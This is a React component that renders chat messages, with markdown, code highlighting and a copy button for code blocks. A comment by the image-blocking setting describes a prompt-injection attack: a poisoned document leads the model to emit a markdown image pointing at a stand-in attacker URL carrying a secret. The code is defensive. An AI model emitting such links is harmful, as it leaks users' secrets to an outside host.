import { ComponentPropsWithoutRef, isValidElement, ReactNode, useRef, useState } from "react";
import ReactMarkdown, { ExtraProps } from "react-markdown";
import remarkGfm from "remark-gfm";
import rehypeHighlight from "rehype-highlight";
import { ChatMessage } from "../api/client";

function extractLanguage(children: ReactNode): string {
  if (isValidElement<{ className?: string }>(children)) {
    const cls = children.props.className ?? "";
    const match = cls.match(/language-([a-z0-9_+-]+)/i);
    if (match) return match[1];
  }
  return "Code";
}

function CodeBlock({ node: _node, children, ...props }: ComponentPropsWithoutRef<"pre"> & ExtraProps) {
  const pre = useRef<HTMLPreElement>(null);
  const [copied, setCopied] = useState(false);
  const lang = extractLanguage(children);

  async function copy() {
    await navigator.clipboard.writeText(pre.current?.innerText ?? "");
    setCopied(true);
    window.setTimeout(() => setCopied(false), 1500);
  }

  return (
    <div className="code-block">
      <div className="code-bar">
        <span className="code-lang">{lang}</span>
        <button className="copy-btn" type="button" onClick={copy}>
          {copied ? "Copied" : "Copy"}
        </button>
      </div>
      <pre ref={pre} {...props}>
        {children}
      </pre>
    </div>
  );
}

interface Props {
  message: ChatMessage;
  pending: boolean;
}

export default function MessageBubble({ message, pending }: Props) {
  if (message.role === "user") {
    return (
      <div className="msg-block user">
        <span className="msg-role">You</span>
        <div className="msg user">{message.content}</div>
      </div>
    );
  }
  return (
    <div className="msg-block assistant">
      <span className="msg-role">Assistant</span>
      <div className="msg assistant">
        {pending && (
          <span className="typing" aria-label="Assistant is typing">
            <i />
            <i />
            <i />
          </span>
        )}
        {/* Raw HTML is not rendered (no rehype-raw). Images are dropped: a prompt-injected document could make the
            model emit ![](https://attacker/?q=<secret>), and the browser would send that request on render. */}
        <ReactMarkdown
          remarkPlugins={[remarkGfm]}
          rehypePlugins={[rehypeHighlight]}
          disallowedElements={["img"]}
          components={{
            pre: CodeBlock,
            a: ({ node: _node, ...props }) => <a {...props} target="_blank" rel="noopener noreferrer" />,
          }}
        >
          {message.content}
        </ReactMarkdown>
        {message.error && (
          <div className="msg-error" role="alert">
            Error: {message.error}
          </div>
        )}
      </div>
    </div>
  );
}
